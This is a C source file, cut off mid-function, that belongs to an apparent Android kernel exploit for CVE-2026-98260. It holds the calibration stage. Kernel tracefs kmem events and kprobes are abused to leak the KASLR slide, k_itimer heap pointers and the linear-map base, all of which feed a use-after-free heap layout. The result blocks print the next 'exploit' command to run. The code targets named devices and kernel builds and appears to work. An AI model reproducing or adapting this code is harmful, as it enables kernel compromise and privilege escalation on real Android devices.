/*
 * calib.c - C rewrite of calib_a / calib_b
 *
 * Replaces the shell + python combo in the PC reference implementation:
 *   calib_a: capture_site.sh -> slide_from_timers.py
 *   calib_b: calib.sh -> solve_lmap.py
 *
 * Why calibration is required:
 *   The KASLR slide changes every boot; all kernel addresses in uaf_plant.c are derived from
 *   slide_addr(link) = link + g_slide; when g_slide stays 0, the computed
 *   addresses are all wrong and the UAF layout is guaranteed to fail. page_offset (linear map base) is used for
 *   object_pfn() to convert k_itimer virtual addresses into PFNs, which also must be measured each boot.
 *
 * calib_a principle:
 *   timer_probe creates a batch of CLOCK_THREAD_CPUTIME_ID timers,
 *   do_timer_create() allocates k_itimer from posix_timers_cache.
 *   In kmem_cache_alloc tracepoint records, bytes_req == bytes_alloc ==
 *   sizeof(struct k_itimer) == 0x108, and the call site is fixed at
 *   do_timer_create+0xa8 == TIMER_LINK + slide. Take the most frequent call site
 *   and subtract TIMER_LINK to obtain the slide.
 *
 * calib_b principle:
 *   Within the same window, sample the mm_page_alloc(order=1) PFN set simultaneously (from text trace)
 *   and the k_itimer virtual address set (from raw trace, filtered by call site).
 *   Scan candidate linear map bases L; the correct L makes the PFNs derived from k_itimer's slab pages
 *   hit the order-1 allocation set heavily.
 */

#define _GNU_SOURCE 1
#include <errno.h>
#include <fcntl.h>
#include <poll.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include "kernel_table.h"
#include "calib.h"
#include "kernel_offsets.h"
#include "kprobe.h"

#define TRACE "/sys/kernel/tracing"
#define TRIGGER TRACE "/events/kmem/rss_stat/trigger"

/* default candidate k_itimer sizes (PKJ110 6.6.118 and common 6.12.x variants) */
static const uint64_t KITIMER_SIZE_DEFAULTS[] = {0x108, 0x100, 0x110, 0x118};

/* Scan range of solve_lmap.py: PKJ110 DRAM starts at 0x80000000,
 * linear map base = PAGE_OFFSET - 0x80000000, must scan below 0xFFFFFF8000000000 */
#define SCAN_START UINT64_C(0xFFFFFF7E00000000)
#define LMAP_END   UINT64_C(0xFFFFFF8C00000000)
#define SCAN_STEP  UINT64_C(0x200000)

/* per-capture cap to avoid exhausting device memory */
#define PER_CPU_CAP   (16u * 1024u * 1024u)
#define TOTAL_CAP     (64u * 1024u * 1024u)

#define MAX_CPU_RAW 16

int timer_probe_main(int argc, char **argv);

/* ------------------------------------------------------------------ small utilities */

static int write_file(const char *path, const char *text)
{
	int fd = open(path, O_WRONLY | O_CLOEXEC);
	ssize_t n;
	size_t len;
	if (fd < 0)
		return -1;
	len = strlen(text);
	n = write(fd, text, len);
	close(fd);
	return n == (ssize_t)len ? 0 : -1;
}

static int truncate_file(const char *path)
{
	int fd = open(path, O_WRONLY | O_CLOEXEC | O_TRUNC);
	if (fd < 0)
		return -1;
	close(fd);
	return 0;
}

static int trigger_cmd(const char *text)
{
	if (!write_file(TRIGGER, text))
		return 0;
	return errno == EEXIST ? 0 : -1;
}

/*
 * Trigger one rss_stat so the enable_event trigger attached to it takes effect.
 * Consistent with capture_site.sh / calib.sh: rss_stat stays enabled across the whole capture window,
 * and is disabled by calib_disarm() after capture (uaf_plant.c's kick_rss disables it right after kicking).
 *
 * 只 touch 一页是不够的：mm/memory.c 的 rss_stat_throttled() 每
 * TASK_RSS_EVENTS_THRESH(=64) 次才放行一次 tracepoint，单页只把计数 +1，
 * 命中率约 1/64。calib_a 靠后面几千次 timer 创建把计数推过阈值，所以侥幸能成；
 * calibrate-b 的 kprobe 窗口里只有 4096 个 timer，一旦触发器没被消费，
 * mm_page_alloc 整个窗口都是 disabled，最后就是 order1_pfns=0。
 * 一次 touch 512 页必跨阈值；低内存时逐级降档 512 -> 128 -> 16。
 */
#define KICK_RSS_PAGES 512U

static void kick_rss(void)
{
	static const unsigned steps[] = { KICK_RSS_PAGES, 128U, 16U };
	size_t s;

	for (s = 0; s < sizeof(steps) / sizeof(steps[0]); s++) {
		size_t len = (size_t)steps[s] * 4096u, i;
		volatile unsigned char *page = mmap(NULL, len, PROT_READ | PROT_WRITE,
						   MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
		if (page == MAP_FAILED)
			continue;
		for (i = 0; i < len; i += 4096u)
			page[i] = 1;
		munmap((void *)page, len);
		return;
	}
	fprintf(stdout, "[config] warn: kick_rss mmap failed, rss_stat may not fire\n");
}

static void set_buffer_kb(const char *value)
{
	if (write_file(TRACE "/buffer_size_kb", value))
		fprintf(stdout, "[config] warn: buffer_size_kb=%s not writable, continue\n", value);
}

/*
 * Arm a kmem event deterministically.
 *
 * The reference implementation arms events *indirectly*: it attaches
 * "enable_event:kmem:<name>" to the kmem/rss_stat trigger and then kicks
 * rss_stat by touching a single anonymous page (kick_rss). Whether that arms
 * anything depends on the per-task RSS counter crossing TASK_RSS_EVENTS_THRESH
 * at that instant -- one 4KiB touch only advances the counter by 1, so it is
 * essentially a coin flip on kernels whose counter was just flushed.
 *
 * calib_a/calib_b usually get away with it because rss_stat stays enabled
 * across the whole timer probe (thousands of further RSS bumps), but the
 * short-lived capture in uaf_plant.c (leak_task) gets exactly one
 * kick and no further RSS growth, so they end up with zero records. Observed
 * reproducibly on Xiaomi 6.6.118-android15-8-g0908354dac1b:
 *     [task] hits=0 foreign=0 task=0  ->  [task] leak failed
 *
 * Prefer the direct write to events/kmem/<name>/enable; keep the trigger only
 * as a fallback for ROMs that refuse the direct write.
 */
/*
 * 把 events/kmem/<name>/enable 读回来。写入成功不等于生效：
 *   1   = 真正在记录
 *   0   = disabled
 *   X   = soft-disabled（被 enable_event 触发器软关过）
 *   +   = soft mode
 * 只有 "1" 才算 armed。原实现只检查 write() 返回值，ROM 上经常是
 * "写成功但事件没开"，最后只看到 order1_pfns=0，无法区分是哪一种失败。
 */
static int read_enable(const char *name, char *buf, size_t len)
{
	char path[192];
	int fd;
	ssize_t n;

	if (!buf || len < 2)
		return -1;
	buf[0] = '?';
	buf[1] = '\0';
	snprintf(path, sizeof(path), TRACE "/events/kmem/%s/enable", name);
	fd = open(path, O_RDONLY | O_CLOEXEC);
	if (fd < 0)
		return -1;
	n = read(fd, buf, len - 1);
	close(fd);
	if (n <= 0)
		return -1;
	buf[n] = '\0';
	buf[strcspn(buf, "\r\n")] = '\0';
	return 0;
}

static int enable_is_live(const char *v)
{
	return v[0] == '1' && v[1] == '\0';
}

static int arm_kmem_event(const char *name)
{
	char path[192], v[16];
	int err, werr;

	snprintf(path, sizeof(path), TRACE "/events/kmem/%s/enable", name);
	errno = 0;
	err = write_file(path, "1\n");
	werr = errno;
	(void)read_enable(name, v, sizeof(v));
	if (!err && enable_is_live(v)) {
		fprintf(stdout, "[config] armed %s directly (enable=%s)\n", name, v);
		return 0;
	}
	if (!err && v[0] == '?') {
		/*
		 * 直写成功但 enable 节点读不回来（只写/只读权限分离的 ROM）。
		 * 旧实现这里就是直接返回 0，后续阶段各自有"记录数"判据，
		 * 不能因为"无法验证"就中止，否则会掐死原本能跑的机器。
		 */
		fprintf(stdout, "[config] armed %s directly (enable node unreadable, unverified)\n", name);
		return 0;
	}
	fprintf(stdout, "[config] direct arm %s %s%s%s (enable=%s), fallback to rss_stat trigger\n",
		name, err ? "failed" : "did not stick",
		err ? ", " : "", err ? strerror(werr ? werr : EIO) : "", v);

	snprintf(path, sizeof(path), "enable_event:kmem:%s\n", name);
	if (trigger_cmd(path)) {
		fprintf(stderr, "[config] error: cannot install enable_event:kmem:%s (%s)\n",
			name, strerror(errno));
		return -1;
	}
	/* 触发器只在 rss_stat 真正 emit 时执行，所以这里必须先开 rss_stat 再 kick；
	 * 调用方随后还会再写一次 rss_stat=1，重复写是幂等的。 */
	if (write_file(TRACE "/events/kmem/rss_stat/enable", "1\n"))
		fprintf(stdout, "[config] warn: cannot enable kmem/rss_stat for trigger\n");
	kick_rss();
	(void)read_enable(name, v, sizeof(v));
	if (v[0] == '?') {
		/*
		 * enable 节点不可读写，只有 trigger 可写：部分 6.6 ROM 就是这样，
		 * 旧实现也是装完 trigger 就往下走。真实判据交给调用方
		 * （calib_a 的 k_itimer 记录数 / calib_b 的自检），这里只报告。
		 */
		fprintf(stdout,
			"[config] armed %s via rss_stat trigger (enable node unreadable, unverified)\n",
			name);
		return 0;
	}
	if (!enable_is_live(v)) {
		/*
		 * 读得到但还是没开：触发器要等 rss_stat 真正 emit。这里不中止，
		 * 保持旧行为（触发器挂着，窗口内总会命中），仅提示。
		 */
		fprintf(stdout,
			"[config] warn: %s not live yet after trigger (enable=%s), "
			"trigger stays armed\n", name, v);
		return 0;
	}
	fprintf(stdout, "[config] armed %s via rss_stat trigger (enable=%s)\n", name, v);
	return 0;
}

/*
 * 直写 enable 在 soft-mode 残留时会"假成功"：enable 文件照样读 1，
 * 但事件其实不记录（uaf_plant.c 的 report_arm 注释里踩过这个坑）。
 * 自检失败时强制装一次 trigger 再试，避免把这种情况误判成 ROM 不支持。
 */
static int force_trigger_arm(const char *name)
{
	char path[192], v[16];

	snprintf(path, sizeof(path), "enable_event:kmem:%s\n", name);
	if (trigger_cmd(path))
		return -1;
	if (write_file(TRACE "/events/kmem/rss_stat/enable", "1\n"))
		return -1;
	kick_rss();
	(void)read_enable(name, v, sizeof(v));
	/* 返回值只表示 trigger 是否装上；生效与否由调用方的记录数自检判定 */
	if (!enable_is_live(v))
		fprintf(stdout, "[config] note: %s enable=%s after trigger, rely on record count\n",
			name, v);
	return 0;
}

static void calib_disarm(void)
{
	write_file(TRACE "/tracing_on", "0\n");
	write_file(TRACE "/events/kmem/rss_stat/enable", "0\n");
	write_file(TRACE "/events/kmem/kmem_cache_alloc/enable", "0\n");
	write_file(TRACE "/events/kmem/mm_page_alloc/enable", "0\n");
	write_file(TRACE "/events/kmem/mm_page_free/enable", "0\n");
	trigger_cmd("!enable_event:kmem:kmem_cache_alloc\n");
	trigger_cmd("!enable_event:kmem:mm_page_alloc\n");
	trigger_cmd("!enable_event:kmem:mm_page_free\n");
}

static uint64_t now_ms(void)
{
	struct timespec ts;
	clock_gettime(CLOCK_MONOTONIC, &ts);
	return (uint64_t)ts.tv_sec * 1000u + (uint64_t)(ts.tv_nsec / 1000000);
}

/*
 * 结果直接打印到终端，不再落盘：最后一行 NEXT 是可以整行复制执行的下一条命令。
 */
static void print_result_block(const char *title, const char *const *lines, size_t n)
{
	size_t i;

	printf("  %s\n", title);
	for (i = 0; i < n; i++)
		printf("  %s\n", lines[i]);
	fflush(stdout);
}

/*
 * auto（一条龙）用：两个报告函数顺手把值留下来，供 main.c 在 fork 出的子进程里
 * 取回并回传父进程。单步 CLI 行为不变，值仍然照常打印。
 */
static uint64_t g_last_slide;
static int g_last_slide_valid;
uint64_t calib_last_slide(void)
{
	return g_last_slide;
}

/*
 * slide 的合法值包含 0（KASLR 关闭，或本次随机到 0），不能用 !slide 判断
 * “没拿到值”，必须用这个标志。
 */
int calib_last_slide_valid(void)
{
	return g_last_slide_valid;
}

/* calibrate-a 的醒目输出：slide + 下一条命令 */
static void report_slide(uint64_t slide)
{
	char slide_line[64], text_line[96], next_line[512];
	const char *lines[3];

	g_last_slide = slide;
	g_last_slide_valid = 1;
	snprintf(slide_line, sizeof(slide_line), "slide = 0x%llx",
		 (unsigned long long)slide);
	snprintf(text_line, sizeof(text_line), "_text = 0x%llx",
		 (unsigned long long)(UINT64_C(0xFFFFFFC080000000) + slide));
	snprintf(next_line, sizeof(next_line),
		 "next: %s calibrate-b --slide 0x%llx",
		 g_prog_path, (unsigned long long)slide);
	lines[0] = slide_line;
	lines[1] = text_line;
	lines[2] = next_line;
	print_result_block("CVE-2026-98260 calibrate-a OK", lines, 3);
}

/* calibrate-b 的醒目输出：page_offset + 下一条命令 */
static void report_page_offset(uint64_t base, uint64_t score, size_t total,
			       const char *slide_str)
{
	char base_line[64], score_line[96], next_line[640];
	char score_text[64];
	const char *lines[3];

	snprintf(score_text, sizeof(score_text), "%llu/%zu",
		 (unsigned long long)score, total);

	snprintf(base_line, sizeof(base_line), "page_offset = 0x%llx",
		 (unsigned long long)base);
	snprintf(score_line, sizeof(score_line), "score       = %s", score_text);
	snprintf(next_line, sizeof(next_line),
		 "next: %s exploit --slide %s --daemon-exit",
		 g_prog_path,
		 slide_str ? slide_str : "<calibrate-a 打印的 slide>");

	lines[0] = base_line;
	lines[1] = score_line;
	lines[2] = next_line;
	print_result_block("CVE-2026-98260 calibrate-b OK", lines, 3);
}

/* -------------------------------------------------- raw trace capture (equivalent to: timeout N dd) */

struct raw_sink {
	size_t len;
	size_t alloc;
	size_t cap;
	uint8_t *buf;
};

/*
 * E2：分配失败返回 -1。
 *
 * 原实现只赋值不检查，两个调用点各自补了一个 `if (!sink.buf)` 兜底——能工作，
 * 但把「必须判空」的约定藏在了调用方。这里把契约显式化（返回码），两个调用点
 * 改为检查返回值，避免以后新增调用点忘记判空。
 */
static int sink_init(struct raw_sink *s, size_t cap)
{
	s->len = 0;
	s->alloc = 1u << 20;
	s->cap = cap;
	s->buf = malloc(s->alloc);
	return s->buf ? 0 : -1;
}

static int sink_reserve(struct raw_sink *s, size_t need)
{
	if (s->len + need <= s->alloc)
		return 0;
	if (s->len >= s->cap)
		return -1;
	while (s->alloc < s->len + need)
		s->alloc *= 2;
	if (s->alloc > s->cap)
		s->alloc = s->cap;
	{
		uint8_t *p = realloc(s->buf, s->alloc);
		if (!p)
			return -1;
		s->buf = p;
	}
	return 0;
}

/* child process: blocking-read the raw pipe and write to pipe (equiv: dd if=... bs=65536) */
static void capture_child(const char *path, int wfd)
{
	int in = open(path, O_RDONLY);
	char buf[65536];
	if (in < 0)
		_exit(1);
	for (;;) {
		ssize_t n = read(in, buf, sizeof(buf));
		if (n < 0) {
			if (errno == EINTR)
				continue;
			break;
		}
		if (n == 0)
			break;
		if (write(wfd, buf, (size_t)n) != n)
			break;
	}
	close(in);
	_exit(0);
}

/* parent: collect with timeout, SIGKILL the child on timeout (equiv: timeout N dd ... &) */
static void capture_raw(struct raw_sink *sink, const char *const *paths,
			int npaths, int seconds)
{
	int fds[MAX_CPU_RAW];
	pid_t pids[MAX_CPU_RAW];
	struct pollfd pfds[MAX_CPU_RAW];
	int n = 0;
	uint64_t deadline;
	int i;

	if (!sink->buf)
		return;
	deadline = now_ms() + (uint64_t)seconds * 1000u;

	for (i = 0; i < npaths && n < MAX_CPU_RAW; i++) {
		int pipe_fd[2];
		pid_t pid;
		if (access(paths[i], R_OK) != 0)
			continue;
		if (pipe(pipe_fd))
			continue;
		pid = fork();
		if (pid == 0) {
			close(pipe_fd[0]);
			capture_child(paths[i], pipe_fd[1]);
			_exit(1);
		}
		close(pipe_fd[1]);
		if (pid < 0) {
			close(pipe_fd[0]);
			continue;
		}
		fds[n] = pipe_fd[0];
		pids[n] = pid;
		n++;
	}
	if (n == 0) {
		fprintf(stderr, "[config] warn: no usable trace_pipe_raw\n");
		return;
	}

	while (now_ms() < deadline && sink->len < sink->cap) {
		uint64_t remain = deadline - now_ms();
		int wait_ms = remain > 200u ? 200 : (int)remain;
		int ready;
		for (i = 0; i < n; i++) {
			pfds[i].fd = fds[i];
			pfds[i].events = POLLIN;
			pfds[i].revents = 0;
		}
		ready = poll(pfds, (nfds_t)n, wait_ms);
		if (ready < 0) {
			if (errno == EINTR)
				continue;
			break;
		}
		if (ready == 0)
			continue;
		for (i = 0; i < n; i++) {
			ssize_t got;
			if (fds[i] < 0 || !(pfds[i].revents & POLLIN))
				continue;
			if (sink_reserve(sink, 65536))
				break;
			got = read(fds[i], sink->buf + sink->len, sink->alloc - sink->len);
			if (got < 0) {
				if (errno == EINTR || errno == EAGAIN)
					continue;
				close(fds[i]);
				fds[i] = -1;
				continue;
			}
			if (got == 0) {
				close(fds[i]);
				fds[i] = -1;
				continue;
			}
			sink->len += (size_t)got;
		}
	}

	for (i = 0; i < n; i++) {
		int st;
		if (fds[i] >= 0)
			close(fds[i]);
		kill(pids[i], SIGKILL);
		while (waitpid(pids[i], &st, 0) < 0 && errno == EINTR) {
		}
	}
}

/* The pure-compute parts of record scanning and lmap solving live in calib_core.c (host unit-testable) */

/* local u64 comparator (pure-compute version in calib_core.c) */
static int cmp_u64_local(const void *a, const void *b)
{
	uint64_t x = *(const uint64_t *)a;
	uint64_t y = *(const uint64_t *)b;
	return (x > y) - (x < y);
}

/* ------------------------------------------------------------------ calib_a */

int calib_a_main(int argc, char **argv)
{
	if (KO_TIMER_ALLOC_PROBE_OFF) {
		/* nezha 方法：kprobe __arm64_sys_getpid 读 %pc，直接得 slide，
		 * 不依赖 timer_link / call_site（绕开 do_timer_create 内联脆弱性）。 */
		uint64_t slide;

		fprintf(stdout, "[calib_a] using kprobe (KO_TIMER_ALLOC_PROBE_OFF != 0) slide path\n");
		if (kprobe_measure_slide(&slide)) {
			fprintf(stderr, "[calib_a] error: kprobe slide measurement failed\n");
			return 1;
		}
		report_slide(slide);
		return 0;
	}

	const struct kernel_offsets *o = kernel_table_get();
	uint64_t sizes[8]; size_t n_sizes = 0;
	if (o->kitimer_size) sizes[n_sizes++] = o->kitimer_size;
	for (size_t ci = 0; ci < sizeof(KITIMER_SIZE_DEFAULTS)/sizeof(KITIMER_SIZE_DEFAULTS[0]); ci++) {
		uint64_t d = KITIMER_SIZE_DEFAULTS[ci]; int dup = 0;
		for (size_t j = 0; j < n_sizes; j++) if (sizes[j] == d) { dup = 1; break; }
		if (!dup) sizes[n_sizes++] = d;
	}
	uint64_t timer_link = o ? o->timer_link : 0;
	struct raw_sink sink;
	const char *paths[1];
	uint64_t *sites = NULL;
	size_t n_sites = 0;
	struct calib_run top[8];
	size_t n_top, i;
	char n_str[32], hold_str[32];
	char *probe_argv[4];
	int rc = 1;
	uint64_t slide = 0;
	int found = 0;

	if (!timer_link) {
		fprintf(stderr, "[calib_a] error: profile missing timer_link\n");
		return 1;
	}

	snprintf(n_str, sizeof(n_str), "%d", argc > 1 ? atoi(argv[1]) : 2048);
	snprintf(hold_str, sizeof(hold_str), "%d", argc > 2 ? atoi(argv[2]) : 2);

	fprintf(stdout, "[calib_a] collecting call sites (timer_link=%#llx, probe %s / hold %ss)\n",
		(unsigned long long)timer_link, n_str, hold_str);

	calib_disarm();
	set_buffer_kb("16384\n");
	truncate_file(TRACE "/trace");
	if (arm_kmem_event("kmem_cache_alloc")) {
		fprintf(stderr, "[calib_a] error: cannot arm kmem_cache_alloc (tracefs not writable?)\n");
		calib_disarm();
		return 1;
	}
	if (write_file(TRACE "/events/kmem/rss_stat/enable", "1\n")) {
		fprintf(stderr, "[calib_a] error: cannot enable kmem/rss_stat\n");
		calib_disarm();
		return 1;
	}
	kick_rss();
	truncate_file(TRACE "/trace");
	write_file(TRACE "/tracing_on", "1\n");

	probe_argv[0] = (char *)"timer_probe";
	probe_argv[1] = n_str;
	probe_argv[2] = hold_str;
	probe_argv[3] = NULL;
	if (timer_probe_main(3, probe_argv)) {
		/*
		 * 一个 timer 都没建出来时必须失败。否则接下来扫到的全是系统里
		 * 其它进程的 kmem 记录，会算出一个看起来像样、实际完全错误的
		 * slide（实测 probe=0 时得到 0x2de16a24d0，_text 落到 vmalloc 区）。
		 */
		fprintf(stderr, "[calib_a] error: timer probe failed (n=%s), refusing to derive slide from foreign records\n", n_str);
		calib_disarm();
		return 1;
	}

	write_file(TRACE "/tracing_on", "0\n");
	write_file(TRACE "/events/kmem/rss_stat/enable", "0\n");
	trigger_cmd("!enable_event:kmem:kmem_cache_alloc\n");

	paths[0] = TRACE "/per_cpu/cpu0/trace_pipe_raw";
	if (sink_init(&sink, PER_CPU_CAP)) {
		fprintf(stderr, "[calib_a] error: out of memory\n");
		return 1;
	}
	capture_raw(&sink, paths, 1, 5);
	fprintf(stdout, "[calib_a] captured raw=%zu bytes\n", sink.len);

	sites = calib_scan_kitimer(sink.buf, sink.len, 0, 1, 0, sizes, n_sizes, &n_sites);
	if (n_sites)
		fprintf(stdout, "[calib_a] kmem record layout: %s\n",
			calib_kmem_layout == 1 ? "6.13+ (__data_loc name)" :
			"<=6.12 (no name field)");
	if (!sites || !n_sites) {
		fprintf(stdout, "[calib_a] error: no k_itimer records found (multi-size probe)\n");
		goto out;
	}

	n_top = calib_top_values(sites, n_sites, top, 8);
	fprintf(stdout, "[calib_a] candidate call sites: %zu\n", n_top);
	for (i = 0; i < n_top; i++) {
		uint64_t s = top[i].value - timer_link;
		int ok = (top[i].value >= timer_link) &&
			 (s < (UINT64_C(1) << 42));
		if (ok && (s % SCAN_STEP))
			fprintf(stdout, "[calib_a] note: slide not 2MiB-aligned (%#llx), keep as candidate\n",
				(unsigned long long)s);
		fprintf(stdout, "[calib_a]   site=%#llx count=%d slide=%#llx%s\n",
			(unsigned long long)top[i].value, top[i].count,
			(unsigned long long)s, ok ? "" : " (implausible)");
		if (ok && !found) {
			slide = s;
			found = 1;
			if (top[i].count < 64)
				fprintf(stdout, "[calib_a] warn: weak support samples (%d), result may be unstable\n",
					top[i].count);
		}
	}

	if (!found) {
		fprintf(stderr, "[calib_a] error: no plausible slide candidate\n");
		goto out;
	}

	report_slide(slide);
	rc = 0;

out:
	free(sites);
	free(sink.buf);
	if (rc == 0)
		fprintf(stdout, "[calib_a] done\n");
	return rc;
}

/* ------------------------------------------------------------------ calib_b */

/* extract mm_page_alloc order=1 PFNs from text trace (equiv: calib.sh grep+sed) */
static int collect_order1_pfns(uint64_t **out, size_t *out_n)
{
	FILE *f = fopen(TRACE "/trace", "r");
	char line[8192];
	size_t cap = 4096, n = 0;
	uint64_t *arr;

	*out = NULL;
	*out_n = 0;
	if (!f) {
		fprintf(stderr, "[calib_b] error: cannot read " TRACE "/trace\n");
		return -1;
	}
	arr = malloc(cap * sizeof(*arr));
	if (!arr) {
		fclose(f);
		return -1;
	}
	while (fgets(line, sizeof(line), f)) {
		char *p;
		unsigned long long v = 0;
		if (!strstr(line, "mm_page_alloc"))
			continue;
		p = strstr(line, "order=1");
		if (!p)
			continue;
		/* exclude false matches like order=10.. (aligns with reference impl grep "order=1" semantics) */
		if (p[7] >= '0' && p[7] <= '9')
			continue;
		p = strstr(line, "pfn=");
		if (!p)
			continue;
		if (sscanf(p + 4, "%llx", &v) != 1)
			continue;
		if (n == cap) {
			uint64_t *q = realloc(arr, (cap * 2) * sizeof(*arr));
			if (!q)
				break;
			cap *= 2;
			arr = q;
		}
		arr[n++] = (uint64_t)v;
	}
	fclose(f);
	qsort(arr, n, sizeof(*arr), cmp_u64_local);
	*out = arr;
	*out_n = n;
	return 0;
}

/* 数一下文本窗口里的 mm_page_alloc 记录（顺便统计 order=1 的条数） */
static size_t count_page_alloc(size_t *n_order1)
{
	FILE *f = fopen(TRACE "/trace", "r");
	char line[1024];
	size_t n = 0, n1 = 0;

	if (n_order1)
		*n_order1 = 0;
	if (!f)
		return 0;
	while (fgets(line, sizeof(line), f)) {
		char *p;
		if (!strstr(line, "mm_page_alloc:"))
			continue;
		n++;
		p = strstr(line, "order=1");
		if (p && !(p[7] >= '0' && p[7] <= '9'))
			n1++;
	}
	fclose(f);
	if (n_order1)
		*n_order1 = n1;
	return n;
}

/*
 * 在花掉 4096 个 timer 之前，先证明 mm_page_alloc 真的会落记录。
 *
 * 512 页的 kick_rss 只产生 order-0 分配，但足以区分两种完全不同的失败：
 *   - 窗口里一条 mm_page_alloc 都没有  -> 事件没开（arm 失败 / ROM 禁用）
 *   - 有 order-0、没有 order-1          -> 事件是好的，只是这批 timer 复用了
 *                                          cache 里的空闲对象，没新页
 * 返回 0 = 记录正常；-1 = 窗口内一条都没有（调用方应直接报错退出）。
 */
static int page_alloc_selftest(size_t *n_all, size_t *n_1)
{
	*n_all = 0;
	*n_1 = 0;
	(void)write_file(TRACE "/tracing_on", "0\n");
	if (truncate_file(TRACE "/trace"))
		return -1;
	if (write_file(TRACE "/tracing_on", "1\n"))
		return -1;
	kick_rss();
	usleep(20000);
	(void)write_file(TRACE "/tracing_on", "0\n");
	*n_all = count_page_alloc(n_1);
	return *n_all ? 0 : -1;
}

/* resolve slide from the command line only: --slide <hex> */
static int resolve_slide(int argc, char **argv, uint64_t *out)
{
	int i;

	for (i = 1; i < argc; i++) {
		if (!strcmp(argv[i], "--slide") && i + 1 < argc) {
			*out = strtoull(argv[++i], NULL, 0);
			return 0;
		}
	}
	return -1;
}

int calib_b_main(int argc, char **argv)
{
	if (KO_TIMER_ALLOC_PROBE_OFF) {
		/* nezha 方法：timer 指针用 kprobe do_timer_create+<off> 读 %x19 批量获取，
		 * 不再解析 raw trace；order-1 PFN 仍从 mm_page_alloc 文本 trace 读，
		 * page_offset 求解逻辑（calib_pages_from_ptrs + calib_solve_lmap）不变。 */
		uint64_t *k_ptrs = NULL, *k_pfns = NULL, *k_pages = NULL;
		size_t k_n_ptrs = 0, k_n_pfns = 0, k_n_pages = 0;
		size_t k_st_all = 0, k_st_1 = 0;
		uint64_t k_base = 0, k_score = 0;
		int k_probe_n = 4096;
		int k_got = 0;

		for (int ai = 1; ai < argc; ai++) {
			if (!strcmp(argv[ai], "--probe-n") && ai + 1 < argc)
				k_probe_n = atoi(argv[++ai]);
		}

		calib_disarm();
		set_buffer_kb("65536\n");
		truncate_file(TRACE "/trace");
		if (arm_kmem_event("mm_page_alloc")) {
			fprintf(stderr, "[calib_b] error: cannot arm mm_page_alloc\n");
			calib_disarm();
			return 1;
		}
		if (write_file(TRACE "/events/kmem/rss_stat/enable", "1\n")) {
			fprintf(stderr, "[calib_b] error: cannot enable kmem/rss_stat\n");
			calib_disarm();
			return 1;
		}
		/*
		 * 自检：先确认这一窗口真的会落 mm_page_alloc，再花 4096 个 timer。
		 * 原来的写法是"arm 完直接建 timer、读完再报 insufficient samples"，
		 * 事件没开时白白建 4096 个 timer，而且错误信息完全指错方向。
		 */
		if (page_alloc_selftest(&k_st_all, &k_st_1)) {
			/* soft-mode 残留时自检会失败：强制装一次 trigger 再自检 */
			(void)force_trigger_arm("mm_page_alloc");
			if (page_alloc_selftest(&k_st_all, &k_st_1)) {
				char v[16];
				(void)read_enable("mm_page_alloc", v, sizeof(v));
				fprintf(stderr,
					"[calib_b] error: mm_page_alloc is not recording "
					"(enable=%s, %zu records after %u page faults)\n",
					v, k_st_all, KICK_RSS_PAGES);
				calib_disarm();
				return 1;
			}
		}
		fprintf(stdout, "[calib_b] selftest: page_alloc=%zu (order1=%zu)\n",
			k_st_all, k_st_1);
		truncate_file(TRACE "/trace");

		k_ptrs = malloc((size_t)k_probe_n * sizeof(uint64_t));
		if (!k_ptrs) {
			calib_disarm();
			return 1;
		}
		if (kprobe_leak_timer_ptrs(k_ptrs, k_probe_n, &k_got)) {
			fprintf(stderr, "[calib_b] error: kprobe timer leak failed\n");
			free(k_ptrs);
			calib_disarm();
			return 1;
		}
		k_n_ptrs = (size_t)k_got;
		fprintf(stdout, "[calib_b] kprobe leaked %zu timer ptrs\n", k_n_ptrs);

		if (collect_order1_pfns(&k_pfns, &k_n_pfns)) {
			fprintf(stderr, "[calib_b] error: cannot collect order-1 pfns\n");
			free(k_ptrs);
			calib_disarm();
			return 1;
		}
		calib_disarm();
		fprintf(stdout, "[calib_b] order1_pfns=%zu\n", k_n_pfns);

		k_pages = malloc(k_n_ptrs * sizeof(uint64_t));
		if (!k_pages) {
			free(k_ptrs);
			free(k_pfns);
			return 1;
		}
		k_n_pages = calib_pages_from_ptrs(k_ptrs, k_n_ptrs, k_pages);
		fprintf(stdout, "[calib_b] k_itimer=%zu slab_pages=%zu\n",
			k_n_ptrs, k_n_pages);

		if (!k_n_pages) {
			fprintf(stderr,
				"[calib_b] error: no k_itimer slab page decoded (%zu ptrs)\n",
				k_n_ptrs);
			goto kprobe_fail;
		}
		if (!k_n_pfns) {
			/*
			 * 事件本身是活的（上面的自检已经证明），窗口里却没有 order=1：
			 * 多半是这批 timer 复用了 cache 里的空闲对象（上一轮 timer_delete
			 * 留下的），一次新 slab 都没分配。加大数量再试一次即可。
			 */
			fprintf(stderr,
				"[calib_b] error: no order-1 mm_page_alloc in window "
				"(event live, %zu page_alloc records); retry with --probe-n %d\n",
				count_page_alloc(NULL), k_probe_n * 2);
			goto kprobe_fail;
		}
		k_base = calib_solve_lmap(k_pages, k_n_pages, k_pfns, k_n_pfns, &k_score);
		if (!k_score) {
			fprintf(stderr, "[calib_b] error: no candidate base hits the order-1 set\n");
			goto kprobe_fail;
		}

		report_page_offset(k_base, k_score, k_n_pages, NULL);
		free(k_pages); free(k_ptrs); free(k_pfns);
		fprintf(stdout, "[calib_b] done\n");
		return 0;

kprobe_fail:
		free(k_pages); free(k_ptrs); free(k_pfns);
		return 1;
	}

	const struct kernel_offsets *o = kernel_table_get();
	uint64_t sizes[8]; size_t n_sizes = 0;
	if (o->kitimer_size) sizes[n_sizes++] = o->kitimer_size;
	for (size_t ci = 0; ci < sizeof(KITIMER_SIZE_DEFAULTS)/sizeof(KITIMER_SIZE_DEFAULTS[0]); ci++) {
		uint64_t d = KITIMER_SIZE_DEFAULTS[ci]; int dup = 0;
		for (size_t j = 0; j < n_sizes; j++) if (sizes[j] == d) { dup = 1; break; }
		if (!dup) sizes[n_sizes++] = d;
	}
	uint64_t timer_link = o ? o->timer_link : 0;
	uint64_t slide = 0, site_link, best_base = 0, best_score = 0;
	struct raw_sink sink;
	const char *paths[MAX_CPU_RAW];
	char path_buf[MAX_CPU_RAW][64];
	int npaths = 0, cpu;
	uint64_t *ptrs = NULL, *pfns = NULL, *pages = NULL;
	size_t n_ptrs = 0, n_pfns = 0, n_pages = 0;
	size_t st_all = 0, st_1 = 0, w_all = 0;
	char n_str[32], hold_str[32];
	char *probe_argv[4];
	int i;

	if (!timer_link) {
